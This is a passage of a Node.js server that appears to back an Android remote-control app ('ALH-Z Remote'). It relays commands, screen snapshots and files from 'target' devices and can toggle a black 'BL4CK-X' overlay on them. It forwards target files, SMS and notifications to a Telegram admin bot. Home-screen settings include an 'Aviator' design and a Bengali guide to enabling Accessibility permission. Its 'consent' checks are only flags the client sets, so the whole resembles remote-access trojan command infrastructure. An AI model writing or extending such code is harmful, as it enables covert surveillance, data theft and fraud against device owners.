  const nowIso = new Date().toISOString();
  const nextExecStatus = toStandardExecutionStatus(parsed.data.status);
  if (!command.sent_at) command.sent_at = nowIso;
  if (!command.delivered_at) command.delivered_at = nowIso;
  if (!command.received_at) command.received_at = nowIso;
  if (nextExecStatus === "PROCESSING" && !command.processing_at) command.processing_at = nowIso;

  command.execution_status = nextExecStatus;
  command.status = String(parsed.data.status).toLowerCase();
  command.message = parsed.data.message;
  command.error_code =
    parsed.data.error_code || (nextExecStatus === "FAILED" ? "EXECUTION_FAILED" : "");
  command.error_message =
    ["FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED"].includes(nextExecStatus)
      ? (parsed.data.error_message || parsed.data.message)
      : "";
  if (["FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT"].includes(nextExecStatus)) {
    command.failed_stage = "EXECUTION";
    command.suggested_fix = suggestedFixForError(command.error_code, parsed.data.status);
  } else {
    command.failed_stage = "";
    command.suggested_fix = "";
  }
  command.result_data = parsed.data.result_data;
  command.response_data = parsed.data.result_data;
  if (["SUCCEEDED", "FAILED", "REJECTED", "PERMISSION_REQUIRED", "UNSUPPORTED", "TIMEOUT", "CANCELLED"].includes(nextExecStatus)) {
    command.executed_at = nowIso;
  }
  command.updated_at = nowIso;

  if (command.module === "touch" && command.action === "clear_elements" && nextExecStatus === "SUCCEEDED") {
    screenSnapshotsBySessionId.delete(command.session_id);
  }
  if (parsed.data.result_data && (parsed.data.result_data.deviceModel || parsed.data.result_data.bl4ckXActive !== undefined)) {
    const prevTel = deviceTelemetryById.get(req.deviceId) || {};
    deviceTelemetryById.set(req.deviceId, { ...prevTel, ...parsed.data.result_data, lastSeenAt: command.updated_at });
  }
  if (command.module === "bl4ck_x" && nextExecStatus === "SUCCEEDED") {
    const prevTel = deviceTelemetryById.get(req.deviceId) || {};
    const prevCfg = bl4ckXConfigByDeviceId.get(req.deviceId);
    const inferredActive =
      command.action === "BL4CK_X_ON"
        ? true
        : command.action === "BL4CK_X_OFF"
          ? false
          : parsed.data.result_data?.bl4ckXActive !== undefined
            ? String(parsed.data.result_data.bl4ckXActive) === "true"
            : prevCfg?.bl4ck_x_active ?? (prevTel.bl4ck_x_active === true || String(prevTel.bl4ckXActive) === "true");
    const confirmedOverlayText = parsed.data.result_data?.bl4ckXOverlayText
      ? sanitizeBl4ckXOverlayText(parsed.data.result_data.bl4ckXOverlayText, prevCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT)
      : prevCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT;
    upsertBl4ckXConfig(req.deviceId, {
      bl4ck_x_active: inferredActive,
      overlay_text: confirmedOverlayText,
      updated_at: command.updated_at,
    });
    persistStateToDisk();
    deviceTelemetryById.set(req.deviceId, {
      ...prevTel,
      bl4ck_x_active: inferredActive,
      bl4ckXActive: String(inferredActive),
      bl4ck_x_overlay_text: confirmedOverlayText,
      bl4ckXOverlayText: confirmedOverlayText,
      lastSeenAt: command.updated_at,
    });
  }

  appendAdminActivityLog(command.session_id, {
    category: nextExecStatus === "FAILED" ? "error" : "operation",
    module: command.module,
    action: command.action,
    status: nextExecStatus,
    actor_device_id: req.deviceId,
    message: parsed.data.message || `${command.module}.${command.action} -> ${nextExecStatus}`,
  });

  sendToDeviceSockets(command.controller_device_id, {
    type: "admin_command_result",
    session_id: command.session_id,
    from_device_id: req.deviceId,
    payload: command,
  });

  return res.json({ command });
});

app.post("/api/admin/bl4ck-x/status", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    active: z.boolean(),
    session_id: z.string().uuid().optional().nullable(),
    reason: z.string().trim().max(240).optional(),
    overlay_text: z.string().max(320).optional().nullable(),
    overlayText: z.string().max(320).optional().nullable(),
  });
  const parsed = schema.safeParse(req.body || {});
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid BL4CK-X status payload." });
  }

  const nowIso = new Date().toISOString();
  const { active, session_id, reason } = parsed.data;
  const rawOverlay = parsed.data.overlay_text ?? parsed.data.overlayText;
  const existingCfg = bl4ckXConfigByDeviceId.get(req.deviceId);
  const nextOverlayText =
    rawOverlay != null && String(rawOverlay).trim().length > 0
      ? sanitizeBl4ckXOverlayText(rawOverlay, existingCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT)
      : existingCfg?.overlay_text || BL4CK_X_DEFAULT_OVERLAY_TEXT;

  upsertBl4ckXConfig(req.deviceId, {
    bl4ck_x_active: active,
    overlay_text: nextOverlayText,
    updated_at: nowIso,
  });
  persistStateToDisk();

  const statusLabel = active ? "BL4CK-X Active" : "BL4CK-X Inactive";
  const prevTel = deviceTelemetryById.get(req.deviceId) || {};
  deviceTelemetryById.set(req.deviceId, {
    ...prevTel,
    bl4ck_x_active: active,
    bl4ckXActive: String(active),
    bl4ck_x_overlay_text: nextOverlayText,
    bl4ckXOverlayText: nextOverlayText,
    lastSeenAt: nowIso,
  });

  const payload = {
    device_id: req.deviceId,
    bl4ck_x_active: active,
    overlay_text: nextOverlayText,
    bl4ck_x_overlay_text: nextOverlayText,
    status: statusLabel,
    reason: reason || (active ? "bl4ck_x_active" : "target_exit"),
    updated_at: nowIso,
  };

  const notifiedControllers = new Set();
  for (const sess of remoteSessionsById.values()) {
    if (sess.target_device_id !== req.deviceId) continue;
    if (!["requested", "approved", "active"].includes(sess.status)) continue;
    if (session_id && sess.id !== session_id) continue;

    appendAdminActivityLog(sess.id, {
      category: "operation",
      module: "bl4ck_x",
      action: active ? "BL4CK_X_ON" : "BL4CK_X_EXIT",
      status: "SUCCEEDED",
      actor_device_id: req.deviceId,
      message: reason || statusLabel,
    });
    sendToDeviceSockets(sess.controller_device_id, {
      type: "bl4ck_x_status",
      session_id: sess.id,
      from_device_id: req.deviceId,
      payload,
    });
    notifiedControllers.add(sess.controller_device_id);
  }

  for (const pair of devicePairsById.values()) {
    if (pair.status !== "active" || pair.target_device_id !== req.deviceId) continue;
    if (!notifiedControllers.has(pair.controller_device_id)) {
      sendToDeviceSockets(pair.controller_device_id, {
        type: "bl4ck_x_status",
        session_id: session_id || "",
        from_device_id: req.deviceId,
        payload,
      });
    }
  }

  return res.json({ ok: true, ...payload });
});

app.get("/api/admin/sessions/:sessionId/state", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session access." });
  }

  const commands = [];
  for (const cmd of adminCommandsById.values()) {
    if (cmd.session_id === sessionId) commands.push(cmd);
  }
  commands.sort((a, b) => new Date(b.created_at).getTime() - new Date(a.created_at).getTime());

  const logs = adminLogsBySession.get(sessionId) || [];
  const files = [];
  for (const f of adminSharedFilesById.values()) {
    if (f.session_id === sessionId) {
      files.push({
        id: f.id,
        session_id: f.session_id,
        sender_device_id: f.sender_device_id,
        name: f.name,
        mime_type: f.mime_type,
        size_bytes: f.size_bytes,
        created_at: f.created_at,
      });
    }
  }

  const targetDev = devicesById.get(session.target_device_id) || null;
  const targetTelemetry = deviceTelemetryById.get(session.target_device_id) || null;
  const bl4ckXCfg = bl4ckXConfigByDeviceId.get(session.target_device_id) || null;
  const bl4ckXActive = Boolean(
    bl4ckXCfg?.bl4ck_x_active ??
      (targetTelemetry &&
        (targetTelemetry.bl4ck_x_active === true || String(targetTelemetry.bl4ckXActive) === "true"))
  );
  const bl4ckXOverlayText = sanitizeBl4ckXOverlayText(
    bl4ckXCfg?.overlay_text || targetTelemetry?.bl4ck_x_overlay_text || targetTelemetry?.bl4ckXOverlayText,
    BL4CK_X_DEFAULT_OVERLAY_TEXT
  );

  return res.json({
    commands: commands.slice(0, 50),
    logs: logs.slice(0, 100),
    files,
    latest_snapshot: screenSnapshotsBySessionId.get(sessionId) || null,
    target_device: targetDev
      ? { ...targetDev, is_online: deviceSockets.has(targetDev.id) || targetDev.is_online }
      : null,
    target_telemetry: targetTelemetry,
    bl4ck_x_active: bl4ckXActive,
    bl4ck_x_overlay_text: bl4ckXOverlayText,
  });
});

app.post("/api/admin/sessions/:sessionId/snapshots", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session snapshot update." });
  }
  if (!["approved", "active"].includes(session.status)) {
    return res.status(403).json({ error: "Session is not active." });
  }

  const snapshotPayload = req.body && typeof req.body === "object" ? req.body : {};
  const snapshotId = String(snapshotPayload.snapshot_id || "").trim();
  if (!snapshotId) {
    return res.status(400).json({ error: "snapshot_id is required." });
  }

  const record = {
    ...snapshotPayload,
    snapshot_id: snapshotId,
    session_id: sessionId,
    updated_at: new Date().toISOString(),
  };
  screenSnapshotsBySessionId.set(sessionId, record);

  const peerId = session.controller_device_id === req.deviceId ? session.target_device_id : session.controller_device_id;
  sendToDeviceSockets(peerId, {
    type: "screen_snapshot_updated",
    session_id: sessionId,
    from_device_id: req.deviceId,
    payload: record,
  });

  return res.status(201).json({ snapshot: record });
});

app.get("/api/admin/sessions/:sessionId/snapshots/latest", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session access." });
  }
  return res.json({ snapshot: screenSnapshotsBySessionId.get(sessionId) || null });
});

app.post("/api/admin/sessions/:sessionId/files", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.sessionId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid session UUID." });

  const sessionId = idCheck.data;
  const session = remoteSessionsById.get(sessionId);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session file transfer." });
  }
  if (!["approved", "active"].includes(session.status)) {
    return res.status(403).json({ error: "Session is not active." });
  }

  const schema = z.object({
    name: z.string().trim().min(1).max(160),
    mime_type: z.string().trim().min(1).max(100).default("application/octet-stream"),
    content_base64: z.string().min(1).max(1500000),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) return res.status(400).json({ error: "Invalid or oversized file payload (max ~1.1 MB)." });

  const rawBuffer = Buffer.from(parsed.data.content_base64, "base64");
  const fileId = crypto.randomUUID();
  const record = {
    id: fileId,
    session_id: sessionId,
    sender_device_id: req.deviceId,
    name: parsed.data.name,
    mime_type: parsed.data.mime_type,
    size_bytes: rawBuffer.length,
    content_base64: parsed.data.content_base64,
    created_at: new Date().toISOString(),
  };
  adminSharedFilesById.set(fileId, record);

  appendAdminActivityLog(sessionId, {
    category: "file",
    module: "files",
    action: "file_shared",
    status: "succeeded",
    actor_device_id: req.deviceId,
    message: `Authorized file shared: ${record.name} (${record.size_bytes} bytes)`,
  });

  const peerId = session.controller_device_id === req.deviceId ? session.target_device_id : session.controller_device_id;
  sendToDeviceSockets(peerId, {
    type: "admin_file_shared",
    session_id: sessionId,
    from_device_id: req.deviceId,
    payload: {
      id: record.id,
      name: record.name,
      mime_type: record.mime_type,
      size_bytes: record.size_bytes,
      created_at: record.created_at,
    },
  });

  return res.status(201).json({
    file: {
      id: record.id,
      session_id: record.session_id,
      sender_device_id: record.sender_device_id,
      name: record.name,
      mime_type: record.mime_type,
      size_bytes: record.size_bytes,
      created_at: record.created_at,
    },
  });
});

app.get("/api/admin/files/:fileId", requireDeviceAuth, (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.fileId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid file UUID." });

  const record = adminSharedFilesById.get(idCheck.data);
  if (!record) return res.status(404).json({ error: "Shared file not found." });

  const session = remoteSessionsById.get(record.session_id);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized file download." });
  }
  return res.json({ file: record });
});

// ============================================================================
// 7B. TELEGRAM BOT & AUTHORIZED FILE DELIVERY API
// ============================================================================
function redactSensitiveContent(rawText) {
  let text = String(rawText || "");
  // Redact OTP / verification codes / PINs / CVV / card digits
  text = text.replace(/\b(?:otp|code|pin|cvv|passcode|verification)\s*[:#-]?\s*\d{3,8}\b/gi, "[REDACTED_CODE]");
  text = text.replace(/\b\d{4}[-\s]?\d{4}[-\s]?\d{4}[-\s]?\d{4}\b/g, "[REDACTED_CARD]");
  text = text.replace(/\bpassword\s*[:=]\s*\S+/gi, "password: [REDACTED]");
  return text;
}

app.get("/api/telegram/status", requireDeviceAuth, (req, res) => {
  const sessionIdFilter = typeof req.query.session_id === "string" ? req.query.session_id : "";
  const transfers = [...telegramTransfersById.values()]
    .filter((t) => {
      const authorizedParticipant =
        t.controller_device_id === req.deviceId || t.target_device_id === req.deviceId;
      if (!authorizedParticipant) return false;
      if (sessionIdFilter && t.session_id !== sessionIdFilter) return false;
      return true;
    })
    .sort((a, b) => new Date(b.created_at).getTime() - new Date(a.created_at).getTime())
    .slice(0, 25)
    .map(buildPublicTelegramTransfer);

  const activeTransfer =
    transfers.find((t) => ["requested", "uploading", "delivering"].includes(t.status)) || null;

  return res.json({
    bot: telegramBridge.getStatusSummary(),
    active_transfer: activeTransfer,
    transfers,
  });
});

app.post("/api/telegram/transfers/request", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    session_id: z.string().uuid(),
    category: z.string().trim().min(1).max(60),
    file_name: z.string().trim().min(1).max(160).default("requested_item"),
    mime_type: z.string().trim().max(100).default("application/octet-stream"),
    size_bytes: z.number().int().nonnegative().default(0),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid Telegram transfer request payload." });
  }

  const session = remoteSessionsById.get(parsed.data.session_id);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session access." });
  }
  if (!["approved", "active"].includes(session.status)) {
    return res.status(403).json({ error: "Remote session must be active before requesting transfers." });
  }

  const nowIso = new Date().toISOString();
  const transferId = crypto.randomUUID();
  const targetDevice = devicesById.get(session.target_device_id);
  const transfer = {
    id: transferId,
    session_id: session.id,
    controller_device_id: session.controller_device_id,
    target_device_id: session.target_device_id,
    target_device_name: targetDevice?.device_name || session.target_device_name || "Android Target Device",
    category: parsed.data.category,
    file_name: path.basename(parsed.data.file_name),
    mime_type: parsed.data.mime_type,
    size_bytes: parsed.data.size_bytes,
    progress_percent: 5,
    status: "requested",
    status_label: "Awaiting Target Approval",
    authorization_status: "Pending Explicit Target Owner Consent",
    delivery_result: "Waiting for Target user consent & file upload",
    telegram_message_id: null,
    temp_path: null,
    text_preview: null,
    created_at: nowIso,
    updated_at: nowIso,
    completed_at: null,
  };
  telegramTransfersById.set(transferId, transfer);
  broadcastTelegramTransferUpdate(transfer);

  return res.status(201).json({ transfer: buildPublicTelegramTransfer(transfer) });
});

app.post(
  "/api/telegram/transfers/upload",
  requireDeviceAuth,
  express.raw({ type: "application/octet-stream", limit: "26mb" }),
  async (req, res) => {
    const sessionId = String(req.headers["x-session-id"] || "").trim();
    const consentHeader = String(req.headers["x-consent-approved"] || "").trim().toLowerCase();
    const rawFileName = String(req.headers["x-file-name"] || "authorized_file").trim();
    const safeFileName = path.basename(rawFileName).replace(/[^\w.\- ()]/g, "_").slice(0, 140) || "authorized_file";
    const mimeType = String(req.headers["x-mime-type"] || "application/octet-stream").trim().slice(0, 100);
    const category = String(req.headers["x-file-category"] || "document").trim().slice(0, 60);
    const requestedTransferId = String(req.headers["x-transfer-id"] || "").trim();
    const snapshotIdHeader = String(req.headers["x-snapshot-id"] || "").trim().slice(0, 100);
    const elementCountHeader = req.headers["x-element-count"] != null ? Number(req.headers["x-element-count"]) : null;
    const captureTimeHeader = String(req.headers["x-capture-time"] || "").trim().slice(0, 80);

    if (!uuidSchema.safeParse(sessionId).success) {
      return res.status(400).json({ error: "Valid X-Session-Id header is required." });
    }
    if (consentHeader !== "true") {
      return res.status(403).json({
        error: "Explicit Target device owner consent (X-Consent-Approved: true) is required before Telegram delivery.",
      });
    }

    const session = remoteSessionsById.get(sessionId);
    if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
      return res.status(403).json({ error: "Unauthorized session transfer." });
    }
    if (!["approved", "active"].includes(session.status)) {
      return res.status(403).json({ error: "Session is not active." });
    }

    const buffer = Buffer.isBuffer(req.body) ? req.body : Buffer.alloc(0);
    if (buffer.length === 0) {
      return res.status(400).json({ error: "Uploaded binary file body is empty." });
    }

    const transferId =
      requestedTransferId && uuidSchema.safeParse(requestedTransferId).success
        ? requestedTransferId
        : crypto.randomUUID();

    const nowIso = new Date().toISOString();
    const targetDevice = devicesById.get(session.target_device_id);
    const existing = telegramTransfersById.get(transferId);
    if (existing && existing.status === "cancelled") {
      return res.status(409).json({ error: "Transfer was already cancelled." });
    }

    const tempFilePath = path.join(TELEGRAM_TEMP_DIR, `${transferId}_${safeFileName}`);
    await fsp.writeFile(tempFilePath, buffer);

    const transfer = existing || {
      id: transferId,
      session_id: session.id,
      controller_device_id: session.controller_device_id,
      target_device_id: session.target_device_id,
      target_device_name:
        String(req.headers["x-target-device-name"] || "").trim() ||
        targetDevice?.device_name ||
        session.target_device_name ||
        "Android Target Device",
      category,
      file_name: safeFileName,
      mime_type: mimeType,
      size_bytes: buffer.length,
      progress_percent: 60,
      status: "delivering",
      status_label: "Delivering to Telegram Admin",
      authorization_status: "Explicitly Approved by Target Owner",
      delivery_result: "Uploading to Telegram Bot...",
      telegram_message_id: null,
      snapshot_id: snapshotIdHeader,
      detected_element_count: Number.isFinite(elementCountHeader) ? elementCountHeader : null,
      capture_time: captureTimeHeader,
      temp_path: tempFilePath,
      text_preview: null,
      created_at: nowIso,
      updated_at: nowIso,
      completed_at: null,
    };

    transfer.category = category;
    transfer.file_name = safeFileName;
    transfer.mime_type = mimeType;
    transfer.size_bytes = buffer.length;
    if (snapshotIdHeader) transfer.snapshot_id = snapshotIdHeader;
    if (Number.isFinite(elementCountHeader)) transfer.detected_element_count = elementCountHeader;
    if (captureTimeHeader) transfer.capture_time = captureTimeHeader;
    transfer.temp_path = tempFilePath;
    transfer.status = "delivering";
    transfer.status_label = "Delivering to Telegram Admin";
    transfer.authorization_status = "Explicitly Approved by Target Owner";
    transfer.progress_percent = 65;
    transfer.delivery_result = "Sending authorized file to Telegram Admin...";
    transfer.updated_at = nowIso;

    telegramTransfersById.set(transferId, transfer);
    broadcastTelegramTransferUpdate(transfer);

    const delivery = await telegramBridge.deliverAuthorizedFile(transfer, tempFilePath);
    transfer.temp_path = null; // Guaranteed removed by deliverAuthorizedFile()
    const doneIso = new Date().toISOString();
    transfer.updated_at = doneIso;
    transfer.completed_at = doneIso;

    if (delivery.ok) {
      transfer.status = "delivered";
      transfer.status_label = "Delivered";
      transfer.progress_percent = 100;
      transfer.telegram_message_id = delivery.telegramMessageId || null;
      transfer.delivery_result = delivery.message;
      appendAdminActivityLog(session.id, {
        category: "file",
        module: "telegram",
        action: "telegram_file_delivered",
        status: "succeeded",
        actor_device_id: req.deviceId,
        message: `Delivered ${safeFileName} (${buffer.length} bytes) to Telegram Admin`,
      });
    } else {
      transfer.status = delivery.code === "ERR_TRANSFER_CANCELLED" ? "cancelled" : "failed";
      transfer.status_label = transfer.status === "cancelled" ? "Cancelled" : "Failed";
      transfer.progress_percent = transfer.status === "cancelled" ? 0 : 100;
      transfer.delivery_result = delivery.message;
      appendAdminActivityLog(session.id, {
        category: "error",
        module: "telegram",
        action: "telegram_file_failed",
        status: "failed",
        actor_device_id: req.deviceId,
        message: delivery.message,
      });
    }

    broadcastTelegramTransferUpdate(transfer);
    return res.status(delivery.ok ? 200 : 502).json({
      ok: delivery.ok,
      transfer: buildPublicTelegramTransfer(transfer),
      bot: telegramBridge.getStatusSummary(),
      error: delivery.ok ? null : delivery.message,
    });
  }
);

app.post("/api/telegram/transfers/text", requireDeviceAuth, async (req, res) => {
  const schema = z.object({
    session_id: z.string().uuid(),
    category: z.enum(["sms", "notification", "document", "log"]).default("notification"),
    title: z.string().trim().min(1).max(160),
    content: z.string().trim().min(1).max(4000),
    consent_approved: z.literal(true),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Explicit consent and valid selected item payload are required." });
  }

  const session = remoteSessionsById.get(parsed.data.session_id);
  if (!session || (session.controller_device_id !== req.deviceId && session.target_device_id !== req.deviceId)) {
    return res.status(403).json({ error: "Unauthorized session access." });
  }
  if (!["approved", "active"].includes(session.status)) {
    return res.status(403).json({ error: "Session is not active." });
  }

  const redactedPreview = redactSensitiveContent(parsed.data.content);
  const transferId = crypto.randomUUID();
  const nowIso = new Date().toISOString();
  const targetDevice = devicesById.get(session.target_device_id);

  const transfer = {
    id: transferId,
    session_id: session.id,
    controller_device_id: session.controller_device_id,
    target_device_id: session.target_device_id,
    target_device_name: targetDevice?.device_name || session.target_device_name || "Android Target Device",
    category: parsed.data.category,
    file_name: parsed.data.title,
    mime_type: "text/plain",
    size_bytes: Buffer.byteLength(redactedPreview, "utf8"),
    progress_percent: 65,
    status: "delivering",
    status_label: "Delivering to Telegram Admin",
    authorization_status: "Explicitly Approved by Target Owner (Redacted)",
    delivery_result: "Sending single user-approved redacted item...",
    telegram_message_id: null,
    temp_path: null,
    text_preview: redactedPreview,
    created_at: nowIso,
    updated_at: nowIso,
    completed_at: null,
  };

  telegramTransfersById.set(transferId, transfer);
  broadcastTelegramTransferUpdate(transfer);

  const delivery = await telegramBridge.deliverAuthorizedFile(transfer, null);
  const doneIso = new Date().toISOString();
  transfer.updated_at = doneIso;
  transfer.completed_at = doneIso;
  transfer.text_preview = null;

  if (delivery.ok) {
    transfer.status = "delivered";
    transfer.status_label = "Delivered";
    transfer.progress_percent = 100;
    transfer.telegram_message_id = delivery.telegramMessageId || null;
    transfer.delivery_result = delivery.message;
  } else {
    transfer.status = "failed";
    transfer.status_label = "Failed";
    transfer.progress_percent = 100;
    transfer.delivery_result = delivery.message;
  }

  broadcastTelegramTransferUpdate(transfer);
  return res.status(delivery.ok ? 200 : 502).json({
    ok: delivery.ok,
    transfer: buildPublicTelegramTransfer(transfer),
    bot: telegramBridge.getStatusSummary(),
    error: delivery.ok ? null : delivery.message,
  });
});

app.post("/api/telegram/verification", requireDeviceAuth, async (req, res) => {
  const schema = z
    .object({
      pair_code: z.string().trim().regex(/^\d{6}$/).optional(),
      idempotency_key: z.string().trim().min(4).max(120).optional(),
      title: z.string().trim().max(160).optional(),
      content: z.string().trim().max(4000).optional(),
    })
    .refine(
      (v) => Boolean(v.pair_code || v.content),
      "Provide pair_code for Pair Code Verification."
    );

  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Valid pair_code is required." });
  }

  const device = devicesById.get(req.deviceId);
  if (!device || device.is_revoked) {
    return res.status(404).json({ error: "Registered device not found." });
  }

  const extractedFromContent = parsed.data.content?.match(/\b(\d{6})\b/)?.[1] || "";
  const submittedPairCode = parsed.data.pair_code || extractedFromContent || device.permanent_pair_code;
  if (!submittedPairCode || !/^\d{6}$/.test(submittedPairCode)) {
    return res.status(400).json({ error: "Valid 6-digit pair_code is required." });
  }

  if (device.permanent_pair_code && submittedPairCode !== device.permanent_pair_code) {
    return res.status(400).json({
      code: "PAIR_CODE_MISMATCH",
      error: "Submitted Pair Code does not match device's registered permanent Pair Code.",
    });
  }

  const dedupKey = parsed.data.idempotency_key
    ? `idem:${req.deviceId}:${parsed.data.idempotency_key}`
    : `pair:${req.deviceId}:${submittedPairCode}`;
  const existingNotice = telegramVerificationDedup.get(dedupKey);
  if (existingNotice) {
    const ageMs = Date.now() - new Date(existingNotice.timestampIso).getTime();
    if (parsed.data.idempotency_key || ageMs < 60_000) {
      return res.status(200).json({
        ok: true,
        deduplicated: true,
        telegram_message_id: existingNotice.telegramMessageId || null,
        formatted_html: existingNotice.formattedHtml || null,
        bot: telegramBridge.getStatusSummary(),
      });
    }
  }

  const delivery = await telegramBridge.sendPairCodeVerificationNotice({
    targetDeviceName: device.device_name,
    targetDeviceModel: device.model,
    targetDeviceManufacturer: device.manufacturer,
    pairCode: submittedPairCode,
    timestamp: new Date(),
  });

  if (delivery.ok) {
    telegramVerificationDedup.set(dedupKey, {
      timestampIso: new Date().toISOString(),
      deviceId: req.deviceId,
      pairCode: submittedPairCode,
      telegramMessageId: delivery.telegramMessageId || null,
      formattedHtml: delivery.formattedHtml || null,
    });
    persistStateToDisk();
  }

  return res.status(delivery.ok ? 200 : 502).json({
    ok: delivery.ok,
    deduplicated: false,
    telegram_message_id: delivery.telegramMessageId || null,
    formatted_html: delivery.formattedHtml || null,
    bot: telegramBridge.getStatusSummary(),
    error: delivery.ok ? null : delivery.message,
  });
});

app.post("/api/telegram/transfers/:transferId/cancel", requireDeviceAuth, async (req, res) => {
  const idCheck = uuidSchema.safeParse(req.params.transferId);
  if (!idCheck.success) return res.status(400).json({ error: "Invalid transfer UUID." });

  const transfer = telegramTransfersById.get(idCheck.data);
  if (
    !transfer ||
    (transfer.controller_device_id !== req.deviceId && transfer.target_device_id !== req.deviceId)
  ) {
    return res.status(404).json({ error: "Transfer not found." });
  }

  if (["delivered", "failed", "cancelled"].includes(transfer.status)) {
    return res.json({ transfer: buildPublicTelegramTransfer(transfer) });
  }

  const nowIso = new Date().toISOString();
  transfer.status = "cancelled";
  transfer.status_label = "Cancelled";
  transfer.progress_percent = 0;
  transfer.delivery_result = "Cancelled from ALH-Z Remote";
  transfer.updated_at = nowIso;
  transfer.completed_at = nowIso;
  await cleanupTempTransferFile(transfer.temp_path);
  transfer.temp_path = null;

  broadcastTelegramTransferUpdate(transfer);
  return res.json({ transfer: buildPublicTelegramTransfer(transfer) });
});

// Centralized Express error handlers
// ============================================================================
// 7B. APP CONFIG (HOME SCREEN RULES & TUTORIAL VIDEO URL)
// ============================================================================
const appConfigState = {
  rules: [],
  tutorial_video_url: "",
  main_screen_design: "aviator",
  updated_at: new Date().toISOString(),
};

function broadcastAppConfigUpdated() {
  const payload = {
    type: "app_config_updated",
    rules: appConfigState.rules,
    tutorial_video_url: appConfigState.tutorial_video_url,
    main_screen_design: appConfigState.main_screen_design,
    updated_at: appConfigState.updated_at,
  };
  for (const deviceId of deviceSockets.keys()) {
    sendToDeviceSockets(deviceId, payload);
  }
}

app.get("/api/app-config", requireDeviceAuth, (_req, res) => {
  return res.json({
    rules: appConfigState.rules,
    tutorial_video_url: appConfigState.tutorial_video_url,
    main_screen_design: appConfigState.main_screen_design,
    updated_at: appConfigState.updated_at,
  });
});

app.put("/api/app-config/rules", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    rules: z.array(z.string().trim().min(1).max(300)).max(30),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid rules payload.", details: parsed.error.flatten() });
  }
  appConfigState.rules = parsed.data.rules;
  appConfigState.updated_at = new Date().toISOString();
  broadcastAppConfigUpdated();
  return res.json({
    rules: appConfigState.rules,
    tutorial_video_url: appConfigState.tutorial_video_url,
    updated_at: appConfigState.updated_at,
  });
});

app.put("/api/app-config/tutorial", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    tutorial_video_url: z.string().trim().max(1000).default(""),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid tutorial URL payload." });
  }
  const url = parsed.data.tutorial_video_url;
  if (url && !/^https?:\/\/\S+/i.test(url)) {
    return res.status(400).json({ error: "Tutorial video URL must start with http:// or https://." });
  }
  appConfigState.tutorial_video_url = url;
  appConfigState.updated_at = new Date().toISOString();
  broadcastAppConfigUpdated();
  return res.json({
    rules: appConfigState.rules,
    tutorial_video_url: appConfigState.tutorial_video_url,
    main_screen_design: appConfigState.main_screen_design,
    updated_at: appConfigState.updated_at,
  });
});

app.put("/api/app-config/design", requireDeviceAuth, (req, res) => {
  const schema = z.object({
    main_screen_design: z.enum(["aviator"]),
  });
  const parsed = schema.safeParse(req.body);
  if (!parsed.success) {
    return res.status(400).json({ error: "Invalid design value. Only 'aviator' is supported." });
  }
  appConfigState.main_screen_design = parsed.data.main_screen_design;
  appConfigState.updated_at = new Date().toISOString();
  broadcastAppConfigUpdated();
  return res.json({
    rules: appConfigState.rules,
    tutorial_video_url: appConfigState.tutorial_video_url,
    main_screen_design: appConfigState.main_screen_design,
    updated_at: appConfigState.updated_at,
  });
});

// ============================================================================
// 7C. TARGET MAIN SCREEN BUTTON MANAGER SETTINGS
// ============================================================================
const ALLOWED_TARGET_BUTTONS = {
  home_connect: "Connect",
  home_tutorial_video: "কিভাবে Accessibility Permission ON করবো?",
  home_grant_overlay: "Enable Floating Logo Permission",
  home_toggle_floating_logo: "Show Floating Logo",
  home_open_signal: "Open Signal",
  home_approve_pair: "Approve",
  home_reject_pair: "Reject",
  home_accept_session: "Allow",
  home_decline_session: "Decline",
  home_end_session: "Disconnect",
};

const buttonSettingsByDeviceId = new Map();

function buildDefaultButtonSettings() {
  const out = {};
  for (const [id, originalName] of Object.entries(ALLOWED_TARGET_BUTTONS)) {
    out[id] = {
      original_name: originalName,
      display_name: originalName,
      visible: true,
    };
  }
  return out;
